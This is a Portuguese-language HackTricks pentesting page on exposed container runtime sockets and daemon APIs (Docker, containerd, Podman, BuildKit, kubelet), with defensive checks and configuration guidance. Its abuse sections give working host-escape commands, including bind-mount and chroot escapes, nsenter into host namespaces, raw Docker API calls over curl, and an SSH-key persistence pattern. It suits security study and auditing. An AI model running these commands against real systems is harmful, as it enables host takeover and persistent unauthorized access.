# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Exposição da API de runtime e do daemon

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Visão geral

Muitas invasões reais de contêineres não começam com uma fuga de namespace. Elas começam com acesso ao plano de controle do runtime. Se uma carga de trabalho consegue se comunicar com `dockerd`, `containerd`, CRI-O, Podman ou kubelet por meio de um soquete Unix montado ou de um listener TCP exposto, o invasor pode conseguir solicitar um novo contêiner com mais privilégios, montar o sistema de arquivos do host, ingressar nos namespaces do host ou obter informações confidenciais do nó. Nesses casos, a API do runtime é o verdadeiro limite de segurança, e comprometê-la equivale, na prática, a comprometer o host.

Por isso, a exposição do soquete do runtime deve ser documentada separadamente das proteções do kernel. Um contêiner com seccomp, recursos e confinamento MAC comuns ainda pode estar a uma chamada de API de comprometer o host se `/var/run/docker.sock` ou `/run/containerd/containerd.sock` estiver montado dentro dele. O isolamento de kernel do contêiner atual pode estar funcionando exatamente como deveria, enquanto o plano de gerenciamento do runtime continua totalmente exposto.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Modelos de acesso ao daemon

Tradicionalmente, o Docker Engine expõe sua API privilegiada pelo soquete Unix local em `unix:///var/run/docker.sock`. Historicamente, ela também foi exposta remotamente por meio de listeners TCP, como `tcp://0.0.0.0:2375`, ou de um listener protegido por TLS na porta `2376`. Expor o daemon remotamente sem TLS forte e autenticação de cliente transforma, na prática, a API do Docker em uma interface remota de root.

containerd, CRI-O, Podman e kubelet expõem superfícies semelhantes de alto impacto. Os nomes e fluxos de trabalho diferem, mas a lógica é a mesma. Se a interface permite que o chamador crie cargas de trabalho, monte caminhos do host, obtenha credenciais ou altere contêineres em execução, ela é um canal de gerenciamento privilegiado e deve ser tratada como tal.

Uma interface web de gerenciamento de contêineres pode expor o mesmo limite sem conceder à conta local acesso direto ao soquete. Por exemplo, [o problema #493 do Portainer](https://github.com/portainer/portainer/issues/493) documentou uma redefinição não autenticada da senha do administrador em uma versão legada 1.11.1. Trate uma interface acessível localmente apenas como um ponto de partida para a análise: confirme a versão instalada e o comportamento da autenticação, o controle real do administrador e se o endpoint gerenciado pode criar contêineres com uma montagem vinculada do host com permissão de gravação. [A documentação do Portainer](https://docs.portainer.io/admin/environments/add/docker/socket) informa que o gerenciamento baseado em soquete exige acesso ao soquete do Docker; um endpoint rootless ou restrito altera o impacto no host. Não deduza uma falha de autenticação ou acesso de root ao host apenas pelo nome de um processo, pela porta ou por uma string de versão.

Alguns caminhos locais comuns que vale a pena verificar são:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Stacks mais antigos ou especializados também podem expor endpoints como `dockershim.sock`, `frakti.sock` ou `rktlet.sock`. Eles são menos comuns em ambientes modernos, mas, quando encontrados, devem ser tratados com a mesma cautela, pois representam superfícies de controle do runtime, e não soquetes comuns de aplicativos.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Valide na camada de proxy de gerenciamento as formas equivalentes de montagem da API do Docker

Uma interface de gerenciamento pode permitir a criação de contêineres e, ao mesmo tempo, proibir montagens bind do host. Tanto as strings `HostConfig.Binds` quanto os objetos `HostConfig.Mounts` podem solicitar montagens bind pela API do Docker. Um proxy de criação de contêineres do Portainer verificava `Binds`, mas não detectava entradas de `Mounts` com `Type: "bind"`. Um usuário autenticado sem privilégios de administrador, mas com permissão para criar contêineres, poderia usar o campo alternativo apesar da restrição a montagens bind.<sup>[[3]](#references)[[4]](#references)</sup> O fragmento relevante do corpo da solicitação é:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Se o proxy afetado aceitar a solicitação, o daemon montará a origem com os próprios privilégios; uma montagem de leitura e gravação pode expor arquivos do host ao contêiner. Trata-se de uma falha de autorização no proxy, não de acesso não autenticado ao daemon do Docker. Teste os dois formatos da API ao avaliar a restrição do proxy a montagens bind.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Acesso remoto seguro

Se um daemon precisar ser exposto além do soquete local, a conexão deverá ser protegida com TLS e, de preferência, com autenticação mútua, para que o daemon verifique o cliente e o cliente verifique o daemon. O velho hábito de expor o daemon do Docker em HTTP sem criptografia por conveniência é um dos erros mais perigosos na administração de contêineres, pois a superfície da API é poderosa o suficiente para criar diretamente contêineres privilegiados.

O padrão histórico de configuração do Docker era:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Em hosts baseados em systemd, a comunicação com o daemon também pode aparecer como `fd://`, o que significa que o processo herda um soquete pré-aberto do systemd, em vez de vinculá-lo diretamente. A lição importante não é a sintaxe exata, mas a consequência para a segurança. A partir do momento em que o daemon escuta além de um soquete local com permissões rigorosas, a segurança do transporte e a autenticação do cliente tornam-se obrigatórias, e não apenas medidas de proteção opcionais.

## <span class="translation-source-anchor" id="abuse"></span>Abuso

Se houver um soquete de runtime, confirme qual é, se há um cliente compatível e se o acesso por HTTP bruto ou gRPC é possível:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Esses comandos são úteis porque permitem distinguir entre um caminho inativo, um soquete montado, mas inacessível, e uma API privilegiada ativa. Se o cliente funcionar, a próxima pergunta é se a API pode iniciar um novo contêiner com uma montagem bind do host ou compartilhamento do namespace do host.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Quando não há cliente instalado

A ausência de `docker`, `podman` ou outra CLI amigável não significa que o soquete seja seguro. O Docker Engine usa HTTP pelo soquete Unix, e o Podman expõe tanto uma API compatível com o Docker quanto uma API nativa do Libpod por meio de `podman system service`. Isso significa que um ambiente mínimo com apenas `curl` ainda pode ser suficiente para controlar o daemon:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Para a execução de código PHP restringida por `open_basedir`, [as conexões por soquete Unix continuam sendo uma via separada](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) quando o processo PHP tem permissão no sistema operacional para se conectar.

Isso é importante durante a pós-exploração, pois às vezes os defensores removem os binários de cliente habituais, mas deixam o soquete de gerenciamento montado. Em hosts Podman, lembre-se de que o caminho de alto valor difere entre implantações com e sem privilégios de root: `unix:///run/podman/podman.sock` para instâncias de serviço com root e `unix://$XDG_RUNTIME_DIR/podman/podman.sock` para as sem root.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Exemplo completo: do socket do Docker ao root do host

Se `docker.sock` estiver acessível, a forma clássica de escapar é iniciar um novo contêiner que monte o sistema de arquivos raiz do host e, em seguida, executar `chroot` nele:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Isso proporciona execução direta como root no host por meio do daemon do Docker. O impacto não se limita à leitura de arquivos. Depois de entrar no novo contêiner, o invasor pode alterar arquivos do host, coletar credenciais, implantar mecanismos de persistência ou iniciar outras cargas de trabalho privilegiadas.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Exemplo completo: do socket do Docker aos namespaces do host

Se o invasor preferir entrar nos namespaces em vez de obter apenas acesso ao sistema de arquivos:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Esse caminho chega ao host solicitando ao runtime a criação de um novo contêiner com exposição explícita dos namespaces do host, em vez de explorar o contêiner atual.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Padrão de persistência pelo socket do Docker

O controle do runtime também pode ser usado para persistência, em vez de uma shell de uso único. O padrão genérico consiste em criar um contêiner auxiliar com uma montagem do host, gravar material de acesso autorizado ou um hook de inicialização no sistema de arquivos montado do host e, em seguida, validar que o host o utiliza.

Exemplo de estrutura:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

A mesma ideia pode visar unidades do systemd, fragmentos do cron, arquivos de inicialização de aplicativos ou chaves SSH, dependendo do que o operador deseja demonstrar. O importante é que a alteração persistente seja feita por meio da autoridade do daemon do runtime sobre o sistema de arquivos do host, e não por meio de privilégios adicionais no contêiner original.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Pivot pelo auxiliar da API bruta do Docker

Quando a CLI do Docker não está disponível, o mesmo fluxo de auxiliar com montagem do host pode ser executado por HTTP sobre o socket Unix. O fluxo genérico é: confirmar a API, criar um contêiner auxiliar com uma montagem bind do host, iniciá-lo, criar uma instância de execução e iniciar essa execução.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

A solicitação final `/exec/<id>/start` depende do ID de execução retornado, mas o aspecto de segurança independe dos detalhes exatos do JSON: o acesso bruto à API de um daemon do Docker executado como root basta para solicitar uma carga de trabalho auxiliar com mais privilégios.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Exemplo completo: socket do containerd

Um socket `containerd` montado costuma ser igualmente perigoso:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Se houver um cliente mais parecido com o Docker, `nerdctl` pode ser mais conveniente que `ctr`, pois oferece opções familiares como `--privileged`, `--pid=host` e `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

O impacto continua sendo o comprometimento do host. Mesmo que as ferramentas específicas do Docker não estejam disponíveis, outra API de runtime ainda pode oferecer o mesmo poder administrativo. Em nós do Kubernetes, `crictl` também pode ser suficiente para reconhecimento e interação com contêineres, pois se comunica diretamente com o endpoint CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Socket do BuildKit

É fácil não perceber o `buildkitd`, porque as pessoas costumam pensar nele como “apenas o backend de compilação”, mas o daemon continua sendo um plano de controle privilegiado. Um `buildkitd.sock` acessível pode permitir que um invasor execute etapas de compilação arbitrárias, inspecione os recursos dos workers, use contextos locais do ambiente comprometido, e solicite permissões perigosas, como `network.host` ou `security.insecure`, quando o daemon estiver configurado para permiti-las.

As primeiras interações úteis são:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Se o daemon aceitar solicitações de compilação, teste se as permissões inseguras estão disponíveis:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

O impacto exato depende da configuração do daemon, mas um serviço BuildKit executado como root e com permissões permissivas não é uma conveniência inofensiva para desenvolvedores. Trate-o como outra superfície administrativa de alto valor, especialmente em runners de CI e nós de compilação compartilhados.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>API do Kubelet via TCP

O kubelet não é um runtime de contêiner, mas ainda faz parte do plano de gerenciamento do nó e costuma ser incluído nas discussões sobre limites de confiança. Se a porta segura do kubelet `10250` estiver acessível pela carga de trabalho, ou se as credenciais do nó, os kubeconfigs ou os direitos de proxy forem expostos, o invasor poderá enumerar Pods, recuperar logs, ou executar comandos em contêineres locais do nó sem jamais passar pelo caminho de admissão do servidor da API do Kubernetes.

Comece com uma descoberta simples:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Se o caminho do proxy do kubelet ou do servidor da API autorizar `exec`, um cliente compatível com WebSocket poderá usar isso para executar código em outros contêineres no nó. É também por isso que `nodes/proxy` com apenas permissão `get` é mais perigoso do que parece: a solicitação ainda pode alcançar endpoints do kubelet que executam comandos, e essas interações diretas com o kubelet não aparecem nos logs de auditoria normais do Kubernetes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Verificações

O objetivo dessas verificações é determinar se o contêiner consegue alcançar algum plano de gerenciamento que deveria ter permanecido fora do limite de confiança.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

O que chama a atenção aqui:

- Um soquete de runtime montado costuma ser um recurso de administração direta, e não uma mera divulgação de informações.
- Um listener TCP na porta `2375` sem TLS deve ser tratado como uma condição de comprometimento remoto.
- Variáveis de ambiente como `DOCKER_HOST` geralmente revelam que a carga de trabalho foi projetada intencionalmente para se comunicar com o runtime do host.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Padrões do ambiente de execução

| Ambiente de execução / plataforma | Estado padrão | Comportamento padrão | Enfraquecimento manual comum |
| --- | --- | --- | --- |
| Docker Engine | Soquete Unix local por padrão | `dockerd` escuta no soquete local e o daemon geralmente é executado com privilégios de root | montagem de `/var/run/docker.sock`, exposição de `tcp://...:2375`, TLS fraco ou ausente na porta `2376` |
| Podman | CLI sem daemon por padrão | Não é necessário um daemon privilegiado de longa duração para o uso local comum; os sockets da API ainda podem ser expostos quando `podman system service` está habilitado | expor `podman.sock`, executar o serviço de forma ampla, uso da API com privilégios de root |
| containerd | Socket local privilegiado | API administrativa exposta pelo socket local e geralmente consumida por ferramentas de nível superior | montar `containerd.sock`, amplo acesso a `ctr` ou `nerdctl`, expor namespaces privilegiados |
| CRI-O | Socket local privilegiado | O endpoint CRI destina-se a componentes confiáveis locais ao nó | montar `crio.sock`, expor o endpoint CRI a cargas de trabalho não confiáveis |
| kubelet do Kubernetes | API de gerenciamento local ao nó | O kubelet não deve ser amplamente acessível a partir de Pods; o acesso pode expor o estado dos pods, credenciais e recursos de execução, dependendo da autenticação e autorização | montar sockets ou certificados do kubelet, autenticação fraca do kubelet, rede do host combinada com um endpoint do kubelet acessível |



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [exploração do socket containerd, parte 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Riscos de contorno do servidor da API do Kubernetes](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Comunicado da Portainer - Contorno da restrição de montagem vinculada por meio de HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Segurança de virtualização: casos de ransomware em ESXi e Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
